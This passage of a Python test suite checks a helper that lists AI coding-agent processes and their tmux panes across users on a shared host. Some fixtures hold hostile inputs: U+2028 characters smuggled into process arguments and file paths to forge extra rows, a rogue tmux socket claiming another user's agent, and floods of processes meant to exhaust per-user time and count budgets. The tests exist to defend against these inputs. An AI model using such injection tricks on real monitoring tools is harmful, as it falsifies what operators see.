        over, warnings, runner = [], [], Slow(ps=table)
        with on_darwin(), mock.patch.object(helper, "run_command", runner):
            found = helper.agent_processes(warnings, over=over, owners={1000, 1001})
        self.assertEqual([p["pid"] for p in found], [700])
        self.assertEqual(over, ["crowd"])
        self.assertEqual(runner.charged, 1000)
        self.assertTrue([w for w in warnings if "crowd" in w and "time" in w], warnings)

    def test_slow_arguments_spend_their_own_users_time_only(self):
        # Each of three users has fewer processes than the honest one, so
        # fewest first would read theirs first, and arguments that take
        # long. The time for everybody must not go to them.
        size = helper.ARGS_BATCH
        table = "".join(self.crowd(5 * size, uid=uid, first=uid * 10) for uid in (2000, 3000, 4000))
        table += self.crowd(6 * size, uid=1001, first=50000) + self.MINE
        clock = [1000.0]

        class Slow(FakeRunner):
            def __call__(self, argv, timeout=5, **options):
                if "pid=,args=" in argv:
                    took = 0.01 if options["charge"] == 1001 else 0.9
                    clock[0] += min(took, timeout)
                    if took > timeout:
                        raise subprocess.TimeoutExpired(argv, timeout)
                return FakeRunner.__call__(self, argv, timeout, **options)
        over = []
        with on_darwin(), mock.patch.object(helper.time, "monotonic", lambda: clock[0]), \
                mock.patch.object(helper, "run_command", Slow(ps=table)):
            found = helper.agent_processes([], over=over, owners={1001, 2000, 3000, 4000})
        self.assertEqual([p["pid"] for p in found], [700])
        self.assertNotIn("a", over)
        self.assertEqual(len(over), 3)
        self.assertLessEqual(clock[0] - 1000, helper.ARGS_BUDGET_SECONDS + 1)

    def test_the_probe_looks_at_home_owners_before_system_accounts(self):
        # It counts everybody's, so any number of small accounts come first
        # by size, and the time could go before a person's are read.
        table = "".join("%d 1 %d s%d ? sleep sleep 9\n" % (pid, pid, pid) for pid in range(5000, 5040))
        table += self.crowd(10, uid=1001) + self.MINE
        clock = [1000.0]

        class Slow(FakeRunner):
            def __call__(self, argv, timeout=5, **options):
                if "pid=,args=" in argv:
                    clock[0] += 0.5
                return FakeRunner.__call__(self, argv, timeout, **options)
        with on_darwin(), mock.patch.object(helper.time, "monotonic", lambda: clock[0]), \
                mock.patch.object(helper, "run_command", Slow(ps=table)):
            self.assertEqual([p["pid"] for p in helper.agent_processes([], first={1001})], [700])
            clock[0] = 1000.0
            home = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, home, True)
            with mock.patch.dict(os.environ, {"SWARMBAR_HELPER_HOMES": home}), \
                    mock.patch.object(helper, "home_owner", return_value=("a", 1001, 1001)):
                self.assertEqual([p["pid"] for p in helper.probe()["processes"]], [700])

    def test_every_stage_together_stays_inside_one_limit(self):
        # Each has a budget of its own and several users could each spend
        # one, but the Mac gives a whole snapshot 30 seconds and then ends
        # the helper, for every user of the host.
        table = "".join("%d 1 %d u%d pts/%d agy agy\n" % (uid * 10, uid, uid, uid) for uid in range(1000, 1008))
        clock = [1000.0]

        def run(argv, timeout=5, **options):
            # Nothing here ever answers in time, except the table, late.
            if "-axo" in argv and timeout > helper.TABLE_SECONDS - 1:
                clock[0] += helper.TABLE_SECONDS - 1
                return completed(argv, *reversed(FakeTable(table).ps(argv)))
            clock[0] += timeout
            raise subprocess.TimeoutExpired(argv, timeout)

        def slow_look(uid, work, seconds):
            clock[0] += max(seconds, 0)
            return work() if seconds > 0 else None
        sockets = [("/tmp/tmux-%d/s%d" % (uid, n), uid) for uid in range(1000, 1008) for n in range(8)]
        for system, patched in on_each_system(FakeTable(table)):
            clock[0], over = 1000.0, []
            with self.subTest(system=system), patched, \
                    mock.patch.object(helper.time, "monotonic", lambda: clock[0]), \
                    mock.patch.object(helper, "look_for", slow_look), \
                    mock.patch.object(helper, "tmux_sockets", return_value=sockets), \
                    mock.patch.object(helper, "tmux_identity", return_value={}), \
                    mock.patch.object(helper, "run_command", run):
                self.assertEqual(helper.agent_processes([], over=over, owners=set(range(1000, 1008))), [])
            self.assertLessEqual(clock[0] - 1000, helper.PROCESSES_SECONDS + 1)
            self.assertEqual(len(over), 8)

    def test_a_read_that_never_ends_holds_up_only_its_user(self):
        # A read of /proc waits on the process's own memory, which its user
        # can keep from ever being there, and a thread cannot be killed.
        gate = threading.Event()
        self.addCleanup(gate.set)
        runner = FakeRunner(ps=self.crowd(3) + self.MINE)
        reads = []

        def proc_bytes(pid, name, limit):
            if name == "cmdline" and pid >= 10000:
                reads.append(pid)
                gate.wait(30)
            return runner.table.proc_bytes(pid, name, limit)
        with mock.patch.object(helper, "run_command", runner), on_linux(runner.table), \
                mock.patch.object(helper, "proc_bytes", proc_bytes), \
                mock.patch.object(helper, "ARGS_CALL_SECONDS", 1):
            for turn in range(4):
                over = []
                began = time.monotonic()
                found = helper.agent_processes([], over=over, owners={1000, 1001})
                # Waited for once, and not at all while it is still stuck.
                self.assertLess(time.monotonic() - began, 5 if turn == 0 else 0.9)
                self.assertEqual([p["pid"] for p in found], [700])
                self.assertEqual(over, ["crowd"])
            # One is left waiting, not one more for every snapshot.
            self.assertEqual(reads, [10000])
            gate.set()
            self.assertTrue(wait_until(lambda: helper.late_looks((1000, "arguments")) == 0))
            over = []
            helper.agent_processes([], over=over, owners={1000, 1001})
            self.assertEqual(over, [])

    def held(self, table, *pids):
        """proc_bytes over `table`, reads of these processes' arguments held
        up until the gate opens; the gate; and the pids so read."""
        gate, reads = threading.Event(), []
        self.addCleanup(gate.set)

        def proc_bytes(pid, name, limit):
            if name == "cmdline" and pid in pids:
                reads.append(pid)
                gate.wait(30)
            return table.proc_bytes(pid, name, limit)
        return proc_bytes, gate, reads

    def test_no_request_waits_for_the_process_a_row_names(self):
        # OpenCode's row may name its background service, which is not on the
        # terminal and so is looked at by itself. One loop answers for every
        # user, and that service's user can keep its arguments from being
        # read.
        me, socket_path = os.geteuid(), "/tmp/tmux-x/default"
        table = ("  610 500 %d a pts/2 bash -bash\n  700 610 %d a pts/2 opencode opencode\n"
                 "  720 700 %d a ? opencode opencode serve --service\n" % (me, me, me))
        facts = {700: {"tpgid": "700"},
                 720: {"stdin": "/dev/null", "stat": "Ss", "tpgid": "-1", "sess": "720"}}
        fake = FakeTable(table, facts)
        proc_bytes, gate, reads = self.held(fake, 720)
        recorder = TmuxRecorder(ps=table, panes={socket_path: "%3 610\n"}, facts=facts)

        def answers(*requests):
            out = EventSink()
            loop = threading.Thread(target=helper.serve_requests, args=(
                [json.dumps(dict(request, id=n)) for n, request in enumerate(requests)], mock.Mock()))
            loop.daemon = True
            with mock.patch.object(helper, "_OUT", out):
                loop.start()
                loop.join(10)
                self.assertFalse(loop.is_alive(), "a request is still waiting")
            return [(event.get("sent"), event.get("ok")) for event in out.events]
        paste = {"cmd": "paste", "text": "hi", "pane": {}, "pid": 720, "comm": "opencode"}
        with on_linux(fake), mock.patch.object(helper, "proc_bytes", proc_bytes), \
                mock.patch.object(helper, "run_command", recorder), \
                mock.patch.object(helper, "valid_pane", return_value={
                    "socket": socket_path, "id": "%3", "uid": me}), \
                mock.patch.object(helper, "tmux_socket", return_value=[(socket_path, me)]):
            with mock.patch.object(helper, "TERMINAL_SECONDS", 0.2):
                self.assertEqual(answers(paste, {"cmd": "ping"}, paste, paste, {"cmd": "ping"}),
                                 [(False, None), (None, True), (False, None), (False, None), (None, True)])
            # One read is left behind, not one for every click.
            self.assertEqual(reads, [720])
            gate.set()
            self.assertTrue(wait_until(lambda: helper.late_looks((me, "process")) == 0))
            self.assertEqual(answers(paste), [(True, None)])

    def test_looks_side_by_side_are_not_in_each_others_way(self):
        # Hooks are decided on threads of their own, several at once for one
        # user and beside a snapshot's look at the same user. Each of these
        # reads waits here until all three are under way.
        table = FakeTable("  900 800 1000 u ? sh sh\n  800 1 1000 u ? claude claude\n")
        together, found = threading.Barrier(3), []

        def proc_bytes(pid, name, limit):
            if name == "cmdline":
                together.wait(10)
            return table.proc_bytes(pid, name, limit)
        with on_linux(table), mock.patch.object(helper, "proc_bytes", proc_bytes), \
                mock.patch.object(helper, "peer_pid", return_value=900), \
                mock.patch.object(helper, "peer_uid", return_value=1000), \
                mock.patch.object(helper, "PEER_PS_TIMEOUT", 20):
            threads = [threading.Thread(target=lambda work=work: found.append(work())) for work in (
                lambda: helper.peer_chain(None), lambda: helper.peer_chain(None),
                lambda: sorted(helper.arguments(1000, [900, 800], 20).values()))]
            for thread in threads:
                thread.start()
            for thread in threads:
                thread.join(30)
        self.assertEqual(sorted(found), [["claude", "sh"], ["sh", "claude"], ["sh", "claude"]])

    def test_a_stuck_look_is_charged_to_whose_process_it_is(self):
        # The process above a hook need not be its user's: a set-uid program
        # runs as root wherever anybody started it. Whoever's arguments
        # cannot be read, only looks at that user's processes are given up,
        # and only looks for the same purpose.
        table = FakeTable("  900 800 0 root ? su su\n  800 1 1000 u ? claude claude\n"
                          "  801 1 1000 u ? sh sh\n   50 1 0 root ? claude claude\n")
        proc_bytes, gate, reads = self.held(table, 800)
        with on_linux(table), mock.patch.object(helper, "proc_bytes", proc_bytes), \
                mock.patch.object(helper, "peer_uid", return_value=0), \
                mock.patch.object(helper, "PEER_PS_TIMEOUT", 0.2):
            with mock.patch.object(helper, "peer_pid", return_value=900):
                for _ in range(3):
                    self.assertEqual(helper.peer_chain(None), [])
            self.assertEqual(reads, [800])
            with mock.patch.object(helper, "peer_pid", return_value=50):
                self.assertEqual(helper.peer_chain(None), ["claude"])
            with self.assertRaises(subprocess.SubprocessError):
                helper.process_row(801, 5, 0)
            self.assertEqual(helper.arguments(1000, [801], 5), {801: "sh"})
            gate.set()
            self.assertTrue(wait_until(lambda: helper.late_looks((1000, "process")) == 0))
            self.assertEqual(helper.process_row(801, 5, 0)["args"], "sh")

    def test_names_are_looked_up_only_for_the_users_listed(self):
        # An account with subordinate uids may run a process under each of
        # thousands, and a lookup may be a round trip to a directory server.
        table = "".join("%d 1 %d s ? sleep sleep 9\n" % (pid, pid) for pid in range(20000, 23000))
        table += self.MINE
        for system, patched in on_each_system(FakeTable(table)):
            for owners in ({1001}, None):
                with self.subTest(system=system, owners=owners), patched, \
                        mock.patch("pwd.getpwuid", return_value=mock.Mock(pw_name="alice")) as lookup, \
                        mock.patch.object(helper, "ARGS_BUDGET_SECONDS", 60), \
                        mock.patch.object(helper, "PROCESSES_SECONDS", 60), \
                        mock.patch.object(helper, "run_command", FakeRunner(ps=table)):
                    if owners is None:
                        # Every user's processes are read here, one ps each
                        # on Darwin, so only a few of them.
                        some = "".join(table.splitlines(True)[:20]) + self.MINE
                        with mock.patch.object(helper, "run_command", FakeRunner(ps=some)):
                            found = helper.agent_processes([])
                    else:
                        found = helper.agent_processes([], owners=owners)
                    self.assertEqual([p["user"] for p in found], ["alice"])
                    self.assertEqual(set(call[0][0] for call in lookup.call_args_list), {1001})

    def test_a_processs_arguments_cannot_add_rows(self):
        # U+2028 is printed as it is, and str.splitlines ends a line at it.
        forged = "x\u2028 4242 1 0 0 root pts/1 claude claude"
        table = "  30  1 1000 b pts/1 %s %s\n" % ("sleep", forged) + self.MINE
        for system, patched in on_each_system(FakeTable(table)):
            with self.subTest(system=system), patched, \
                    mock.patch.object(helper, "run_command", FakeRunner(ps=table)):
                found = helper.agent_processes([])
            self.assertEqual([p["pid"] for p in found], [700])
        self.assertEqual([row["pid"] for row in helper.parse_ps(table)], [30, 700])
        done = completed([], 0, "  31  1  1000 1000 b pts/1 sl\u2028 7 1 0 0 r ?\n")
        with mock.patch.object(helper, "run_command", return_value=done):
            self.assertEqual(list(helper.process_table().rows), [1000])

    def test_one_line_is_cut_wherever_it_is_read(self):
        # Across reads as within one, with nothing of the next line lost.
        for sizes in ((1, 2, 3), (5,), (64,), (1,)):
            data, out, begun, at = b"ab\n" + b"c" * 40 + b"\n\nlast", b"", 0, 0
            for turn in range(len(data)):
                size = sizes[turn % len(sizes)]
                kept, begun = helper.cut_lines(data[at:at + size], begun, 8)
                out += kept
                at += size
            self.assertEqual(out, b"ab\n" + b"c" * 8 + b"\n\nlast", sizes)
        done = helper.run_command(["/bin/sh", "-c", "head -c 300000 /dev/zero | tr '\\0' x; echo; echo end"],
                                  timeout=20, line_limit=10, output_limit=100)
        self.assertEqual(done.stdout, b"x" * 10 + b"\nend\n")

    def everything_but_the_table(self, runner):
        """The runner, failing the test should the whole table be listed."""
        def run(argv, timeout=5, **options):
            self.assertFalse(argv[0] == "ps" and "-p" not in argv and "-t" not in argv, argv)
            return runner(argv, timeout, **options)
        return run

    def test_a_press_and_a_peer_ask_only_about_their_own_processes(self):
        # Those two are decided in seconds, whatever the rest of the host
        # is running, so neither may list it.
        me = os.geteuid()
        ps = PS_SAMPLE.replace(" 1000 ", " %d " % me) + self.crowd(2000, uid=me + 1)
        pane = {"socket": "/tmp/tmux-x/default", "id": "%3", "uid": me}
        for system, patched in on_each_system(FakeTable(ps)):
            runner = TmuxRecorder(ps=ps, panes={"/tmp/tmux-x/default": "%3 610\n"})
            with self.subTest(system=system), patched, \
                    mock.patch.object(helper, "run_command", self.everything_but_the_table(runner)), \
                    mock.patch.object(helper, "tmux_socket",
                                      return_value=[("/tmp/tmux-x/default", me)]):
                self.assertTrue(helper.target_still_there(700, "claude", pane))
                with mock.patch.object(helper, "peer_pid", return_value=700), \
                        mock.patch.object(helper, "peer_uid", return_value=me):
                    self.assertEqual(helper.peer_chain(None)[0], "claude")
                    self.assertEqual(helper.home_agent({"pid": 700, "name": "kimi", "start": "1"}, me), None)
            # Nobody else's process was asked about.
            asked = [pid for call in runner.calls if "-p" in call
                     for pid in call[call.index("-p") + 1].split(",")]
            self.assertFalse([pid for pid in asked if int(pid) >= 10000])

    def test_a_chain_that_could_not_be_followed_is_no_chain(self):
        # Cut short it could leave out the Grok above, whose hook must
        # never be held.
        table = FakeTable("  900 800 1000 u ? sh sh\n  800 700 1000 u ? claude claude\n"
                          "  700   1 1000 u ? grok grok\n")

        def proc_bytes(pid, name, limit):
            if pid == 700:
                raise OSError(24, "Too many open files")
            return table.proc_bytes(pid, name, limit)
        with mock.patch.object(helper, "peer_pid", return_value=900), \
                mock.patch.object(helper, "peer_uid", return_value=1000):
            with on_linux(table):
                self.assertEqual(helper.peer_chain(None), ["sh", "claude", "grok"])
                with mock.patch.object(helper, "proc_bytes", proc_bytes):
                    self.assertEqual(helper.peer_chain(None), [])

            def run(argv, timeout=5, **options):
                if argv[-1] == "700":
                    raise subprocess.TimeoutExpired(argv, timeout)
                return completed(argv, *reversed(table.ps(argv)))
            with on_darwin(), mock.patch.object(helper, "run_command", run):
                self.assertEqual(helper.peer_chain(None), [])


class ProcessTimeShareTests(unittest.TestCase):
    """The real process_cwd, so both of a Darwin look's lsof calls are
    seen, at the real ratio of a user's share to the total."""

    def test_a_directorys_name_puts_no_process_in_another(self):
        # Which agent a Kimi or OpenCode session is depends on this, and
        # lsof prints U+2028 as it is.
        lsof = FakeRunner(lsof="p10\nfcwd\nn/w/a\u2028n/w/b\n")
        with on_darwin(), mock.patch.object(helper, "run_command", lsof):
            self.assertEqual(helper.process_cwd(10), "/w/a\u2028n/w/b")

    def setUp(self):
        patches = [
            mock.patch.object(helper, "tmux_sockets", return_value=[]),
            mock.patch.object(helper, "tmux_identity", return_value={}),
            mock.patch("pwd.getpwuid", side_effect=KeyError("no such uid")),
            mock.patch.object(helper, "real_uids", return_value={}),
            mock.patch.object(helper.platform, "system", return_value="Darwin"),
        ]
        for p in patches:
            p.start()
            self.addCleanup(p.stop)

    def test_one_slow_process_spends_only_its_own_users_share(self):
        # find_01KSD5KiSpoMSsUN3wqLUfJn: every call in one look took its
        # timeout from the share as it stood before the look, so a codex
        # whose lsof never finishes got the whole share twice over, held
        # files then cwd, and spent the snapshot's total. Every other user
        # was then left out and named in processes_over.
        ps = "  100  1 1000 slow ttys1 codex codex\n"
        ps += "".join("  %d  1 1001 v ttys2 codex codex\n" % (200 + i) for i in range(3))
        clock = [1000.0]
        spent = {"slow": 0}

        class Runner(FakeRunner):
            def __call__(self, argv, timeout=5, **options):
                if argv[0] == "lsof" and "100" in argv:
                    clock[0] += timeout
                    spent["slow"] += timeout
                    raise subprocess.TimeoutExpired(argv, timeout)
                return FakeRunner.__call__(self, argv, timeout, **options)
        over, warnings = [], []
        with mock.patch.object(helper.time, "monotonic", lambda: clock[0]), \
                mock.patch.object(helper, "run_command", Runner(ps=ps)):
            table = helper.agent_processes(warnings, over=over)
        self.assertEqual([p["pid"] for p in table], [200, 201, 202])
        self.assertNotIn("v", over)
        self.assertEqual(over, ["slow"])
        self.assertLessEqual(spent["slow"], helper.PROCESS_SECONDS_PER_USER + 0.05)


# Several of these tests replace it.
REAL_UIDS = helper.real_uids


class RealUidTests(unittest.TestCase):
    def test_real_uids_are_read_from_proc_or_one_ps(self):
        pid = os.getpid()
        if os.path.isdir("/proc/%d" % pid):
            self.assertEqual(helper.real_uids([pid]), {pid: os.getuid()})
        runner = FakeRunner(ps="  10  1000\n  11 0\n  12 x\nnoise here too\n")
        with mock.patch.object(helper.platform, "system", return_value="Darwin"), \
                mock.patch.object(helper, "run_command", runner):
            self.assertEqual(helper.real_uids([10, 11, 12]), {10: 1000, 11: 0})
        self.assertEqual(runner.calls, [["ps", "-o", "pid=,ruid=", "-p", "10,11,12"]])


class ProcessTableTests(unittest.TestCase):
    def setUp(self):
        patches = [
            mock.patch.object(helper, "process_cwd", return_value="/work"),
            mock.patch.object(helper, "tmux_sockets",
                              return_value=[("/tmp/tmux-1000/default", 1000)]),
            # As if this were root, which may run a client as any owner.
            # TmuxOwnerTests covers who it runs as.
            mock.patch.object(helper, "tmux_identity", return_value={}),
            # No uid in these samples names a real account, so the printed
            # user stands, whoever runs the tests.
            mock.patch("pwd.getpwuid", side_effect=KeyError("no such uid")),
            # Every sample process was started by the user it runs as.
            mock.patch.object(helper, "real_uids", return_value={}),
        ]
        for p in patches:
            p.start()
            self.addCleanup(p.stop)

    def run_table(self, runner, **options):
        """agent_processes over the runner's table, on whichever system this
        is, or is patched to be: /proc is the table's as well."""
        table = getattr(runner, "table", FakeTable(""))
        with mock.patch.object(helper, "run_command", runner), \
                mock.patch.object(helper, "proc_bytes", table.proc_bytes):
            warnings = []
            return helper.agent_processes(warnings, **options), warnings

    def test_parse_ps_keeps_args_with_spaces(self):
        rows = helper.parse_ps(PS_SAMPLE)
        claude = [r for r in rows if r["pid"] == 700][0]
        self.assertEqual(claude["args"], "claude --resume abc --model x")
        self.assertEqual(claude["ppid"], 610)
        self.assertEqual(claude["tty"], "pts/2")
        self.assertEqual(claude["comm"], "claude")
        self.assertEqual([r for r in rows if r["pid"] == 1][0]["tty"], "")

    def test_parse_ps_takes_basename_of_a_path_comm(self):
        rows = helper.parse_ps("  9  1 1000 u ttys001 /opt/bin/codex codex exec go\n")
        self.assertEqual(rows[0]["comm"], "codex")
        self.assertEqual(rows[0]["args"], "codex exec go")

    def test_ps_asks_for_the_uid(self):
        runner = FakeRunner()
        self.run_table(runner)
        ps = [call for call in runner.calls if call[0] == "ps"][0]
        self.assertIn("uid=", ps[-1])
        # GNU width syntax (user:64=) is rejected by BSD ps.
        self.assertNotIn(":", ps[-1])

    def test_user_resolved_from_uid_not_the_truncated_column(self):
        """procps truncates a long name to `longuser+`, which would never
        match the home's owner on the Mac and would drop every session."""
        entry = mock.Mock(pw_name="longusername")
        with mock.patch("pwd.getpwuid", return_value=entry) as lookup:
            rows = helper.parse_ps("  10  1 1001 longuser+ pts/1 claude claude\n")
        lookup.assert_called_with(1001)
        self.assertEqual(rows[0]["user"], "longusername")
        self.assertEqual(rows[0]["uid"], 1001)

    def test_uid_is_never_shipped(self):
        table, _ = self.run_table(FakeRunner())
        self.assertTrue(table)
        self.assertTrue(all("uid" not in p for p in table))

    def test_unknown_uid_keeps_the_printed_user(self):
        rows = helper.parse_ps("  10  1 4242 someone pts/1 claude claude\n")
        self.assertEqual(rows[0]["user"], "someone")

    def test_parse_ps_skips_malformed_lines(self):
        self.assertEqual(helper.parse_ps("garbage\n  x 1 0 u t c a\n  5 1 x u t c a\n"), [])

    def test_kimi_family_carries_its_start_time(self):
        # A Kimi-family session is bound to the process its hook came from,
        # held to this start time, so a reused pid is never taken for it.
        with mock.patch.object(helper, "process_start", side_effect=lambda pid: "start-%d" % pid):
            table, _ = self.run_table(FakeRunner())
        by_pid = dict((p["pid"], p) for p in table)
        self.assertEqual(by_pid[800]["started"], "start-800")
        self.assertNotIn("started", by_pid[700])

    def test_recorded_pid_agents_carry_an_absolute_start_time(self):
        # Claude and Grok name their process by pid in a record of their
        # own, which outlives it, so the Mac holds that pid to having
        # started no later than the record (find_01BavP8BeTkYG8rvykxoMueh).
        with mock.patch.object(helper, "process_started_at", side_effect=lambda pid: 1000.0 + pid):
            table, _ = self.run_table(FakeRunner())
        by_pid = dict((p["pid"], p) for p in table)
        self.assertEqual(by_pid[700]["started_at"], 1700.0)
        self.assertNotIn("started_at", by_pid[800])

    def test_bearcode_found_by_args(self):
        table, _ = self.run_table(FakeRunner())
        pids = sorted(p["pid"] for p in table)
        self.assertEqual(pids, [700, 800])
        bear = [p for p in table if p["pid"] == 800][0]
        self.assertEqual(bear["comm"], "bearcode")
        self.assertIn("bearcode-cli/apps/kimi-code/dist/main.mjs", bear["args"])

    def test_pane_found_through_ancestry(self):
        # Two steps up. What a pane was started with is on its terminal.
        runner = FakeRunner(ps=PS_SAMPLE.replace("pts/1", "pts/2"),
                            panes={"/tmp/tmux-1000/default": "%3 500\n%4 999\n"})
        table, _ = self.run_table(runner)
        claude = [p for p in table if p["pid"] == 700][0]
        self.assertEqual(claude["pane"], {"socket": "/tmp/tmux-1000/default", "id": "%3"})
        self.assertIsNone([p for p in table if p["pid"] == 800][0]["pane"])

    def test_bare_tty_agent_has_no_pane(self):
        runner = FakeRunner(panes={"/tmp/tmux-1000/default": "%4 999\n"})
        table, _ = self.run_table(runner)
        self.assertTrue(all(p["pane"] is None for p in table))

    def test_missing_tmux_means_null_panes_not_failure(self):
        fake = FakeRunner()

        def runner(argv, timeout=5, **options):
            if argv[0] == "tmux":
                raise OSError("no tmux")
            return fake(argv, timeout)
        table, _ = self.run_table(runner)
        self.assertIsNotNone(table)
        self.assertTrue(all(p["pane"] is None for p in table))

    def test_failing_socket_is_skipped_others_still_work(self):
        with mock.patch.object(helper, "tmux_sockets",
                               return_value=[("/tmp/tmux-0/default", 0),
                                             ("/tmp/tmux-1000/default", 1000)]):
            runner = FakeRunner(panes={"/tmp/tmux-1000/default": "%3 610\n"})
            table, _ = self.run_table(runner)
        claude = [p for p in table if p["pid"] == 700][0]
        self.assertEqual(claude["pane"]["id"], "%3")

    def test_ancestry_walk_is_bounded(self):
        parents = {1: 2, 2: 3, 3: 1}
        self.assertIsNone(helper.pane_for(1, parents, {(99, 7): {"socket": "s", "id": "%1"}}, 7))
        chain = dict((n, n + 1) for n in range(1, 100))
        self.assertIsNone(helper.pane_for(1, chain, {(40, 7): {"socket": "s", "id": "%1"}}, 7))
        self.assertEqual(helper.pane_for(1, chain, {(20, 7): {"socket": "s", "id": "%1"}}, 7)["id"],
                         "%1")

    def test_pane_only_from_a_server_of_the_agents_own_user(self):
        # A server owned by uid 1001 claims uid 1000's agent, as the agent
        # itself and as its shell. It never gets it, and the real server
        # still does.
        with mock.patch.object(helper, "tmux_sockets",
                               return_value=[("/tmp/tmux-1001/evil", 1001),
                                             ("/tmp/tmux-1000/default", 1000)]):
            runner = FakeRunner(panes={"/tmp/tmux-1001/evil": "%66 700\n%67 610\n",
                                       "/tmp/tmux-1000/default": "%3 610\n"})
            table, _ = self.run_table(runner)
        claude = [p for p in table if p["pid"] == 700][0]
        self.assertEqual(claude["pane"], {"socket": "/tmp/tmux-1000/default", "id": "%3"})
        with mock.patch.object(helper, "tmux_sockets",
                               return_value=[("/tmp/tmux-1001/evil", 1001)]):
            runner = FakeRunner(panes={"/tmp/tmux-1001/evil": "%66 700\n"})
            table, _ = self.run_table(runner)
        self.assertIsNone([p for p in table if p["pid"] == 700][0]["pane"])

    def test_ps_failure_sets_processes_failed(self):
        table, warnings = self.run_table(FakeRunner(ps_code=1))
        self.assertIsNone(table)
        self.assertTrue(warnings)
        with mock.patch.object(helper, "run_command", FakeRunner(ps_code=1)), \
                mock.patch.object(helper, "manifest", return_value=([], [], [], {})), \
                mock.patch.object(helper, "home_entries", return_value=[]):
            snap = helper.snapshot()
        self.assertTrue(snap["processes_failed"])
        self.assertEqual(snap["processes"], [])

    def test_ps_oserror_returns_none(self):
        def boom(argv, timeout=5, **options):
            raise OSError("no ps")
        with mock.patch.object(helper, "run_command", boom):
            self.assertIsNone(helper.agent_processes([]))

    def test_held_files_only_for_codex_and_agy(self):
        ps = ("  10  1 1000 z ttys001 codex codex\n  11  1 1000 z ttys002 agy agy\n"
              "  12  1 1000 z ttys003 claude claude\n")
        lsof = "p10\nn/h/.codex/sessions/2026/a.jsonl\nn/etc/hosts\nn/h/presence/x.lock\n"
        with mock.patch.object(helper.platform, "system", return_value="Darwin"):
            table, _ = self.run_table(FakeRunner(ps=ps, lsof=lsof))
        by = dict((p["comm"], p) for p in table)
        self.assertEqual(by["codex"]["open"], ["/h/.codex/sessions/2026/a.jsonl"])
        self.assertEqual(by["agy"]["open"], ["/h/presence/x.lock"])
        self.assertEqual(by["claude"]["open"], [])

    def test_lsofs_lines_end_at_a_newline_and_nowhere_else(self):
        # It escapes a line break in a path, but in a UTF-8 locale prints
        # U+2028 as it is, where str.splitlines ends a line. A file's name
        # could then add another to what a process holds, a session's for
        # one.
        ps = "  10  1 1000 z ttys001 codex codex\n"
        lsof = ("p10\nf5\nn/w/x\u2028n/h/.codex/sessions/2026/forged.jsonl\n"
                "f6\nn/h/.codex/sessions/2026/real.jsonl\n")
        with mock.patch.object(helper.platform, "system", return_value="Darwin"):
            table, _ = self.run_table(FakeRunner(ps=ps, lsof=lsof))
        # The odd one is shipped as what it is, a path outside /h.
        self.assertEqual(table[0]["open"], ["/w/x\u2028n/h/.codex/sessions/2026/forged.jsonl",
                                            "/h/.codex/sessions/2026/real.jsonl"])

    def test_held_files_read_proc_on_linux(self):
        ps = "  10  1 1000 z pts/1 codex codex\n"
        links = ["/h/.codex/sessions/r.jsonl", "/dev/null", "/h/.codex/other.jsonl"]
        with mock.patch.object(helper.platform, "system", return_value="Linux"), \
                mock.patch.object(helper, "proc_fd_links", return_value=links):
            table, _ = self.run_table(FakeRunner(ps=ps))
        self.assertEqual(table[0]["open"], ["/h/.codex/sessions/r.jsonl"])
        self.assertFalse(table[0].get("open_failed", False))

    def test_agent_processes_of_one_user_are_bounded(self):
        # Any user can name a process after an agent, as many times as they
        # like. Past a user's share none of theirs is listed and the user is
        # named in `over`, so the Mac reads them as not looked at rather
        # than as no agent running. Other users are untouched.
        ps = "".join("  %d  1 1000 u pts/1 codex codex\n" % (100 + i) for i in range(10))
        ps += "  50  1 1001 v pts/2 codex codex\n"
        over = []
        with mock.patch.object(helper, "run_command", FakeRunner(ps=ps)), \
                mock.patch.object(helper, "MAX_AGENT_PROCESSES_PER_USER", 4):
            table = helper.agent_processes([], over=over)
        self.assertEqual([p["user"] for p in table], ["v"])
        self.assertEqual(over, ["u"])

    def test_agent_processes_are_bounded_in_total(self):
        ps = "".join("  %d  1 %d u%d pts/1 codex codex\n" % (100 + i, 1000 + i, i) for i in range(6))
        over = []
        with mock.patch.object(helper, "run_command", FakeRunner(ps=ps)), \
                mock.patch.object(helper, "MAX_AGENT_PROCESSES", 4):
            table = helper.agent_processes([], over=over)
        self.assertEqual(len(table), 4)
        self.assertEqual(len(over), 2)

    def test_set_uid_processes_never_evict_the_user_they_run_as(self):
        # find_01Gz6oyUuJ3p9GwHwEWZRFwC: ps prints the effective user, and
        # any account can start as many set-uid-root programs named like an
        # agent as it likes. Charged to root, they pushed root over its
        # share and every real root agent out of the snapshot.
        ps = "".join("  %d  1 0 root pts/1 codex codex\n" % (100 + i) for i in range(10))
        ps += "  50  1 0 root pts/2 claude claude\n"
        started_by = dict((100 + i, 1000) for i in range(10))
        started_by[50] = 0
        over, warnings = [], []
        with mock.patch.object(helper, "run_command", FakeRunner(ps=ps)), \
                mock.patch.object(helper, "real_uids", return_value=started_by), \
                mock.patch.object(helper, "MAX_AGENT_PROCESSES_PER_USER", 4):
            table = helper.agent_processes(warnings, over=over)
        self.assertEqual([p["pid"] for p in table], [50])
        self.assertEqual(over, [])
        self.assertTrue([w for w in warnings if "10" in w and "another user" in w], warnings)

    def test_uids_owning_no_home_never_crowd_out_home_owners(self):
        # An account with subordinate uids can run one agent-named process
        # under each of thousands of them. Home owners are fitted first, so
        # those cannot use up the total ahead of anyone whose sessions the
        # snapshot reads, and they are not named in `over`, which is about
        # homes.
        ps = "".join("  %d  1 %d s%d pts/1 codex codex\n" % (100 + i, 5000 + i, i) for i in range(6))
        ps += "".join("  %d  1 1000 u pts/2 codex codex\n" % (200 + i) for i in range(3))
        over, warnings = [], []
        with mock.patch.object(helper, "run_command", FakeRunner(ps=ps)), \
                mock.patch.object(helper, "MAX_AGENT_PROCESSES", 4):
            table = helper.agent_processes(warnings, over=over, owners={1000})
        self.assertEqual(sorted(p["pid"] for p in table if p["user"] == "u"), [200, 201, 202])
        # find_01S3uy6VU588dLgJrWDQAS3i: the Mac reads no record of theirs,
        # so none is looked at or listed.
        self.assertEqual(len(table), 3)
        self.assertEqual(over, [])
        self.assertTrue([w for w in warnings if "own no home" in w], warnings)

    def test_uids_owning_no_home_spend_none_of_the_shared_totals(self):
        # find_01S3uy6VU588dLgJrWDQAS3i: home owners came first only in the
        # count. Descriptors, open files, time and record bytes were still
        # shared with uids owning no home, each at its own caps, so they
        # could spend every total in the first round and leave the owner's
        # codex processes unread or the owner named in processes_over.
        ps = "".join("  %d  1 %d s%d pts/1 codex codex\n" % (100 + i, 5000 + i, i)
                     for i in range(20))
        ps += "".join("  %d  1 1000 u pts/2 codex codex\n" % (200 + i) for i in range(3))
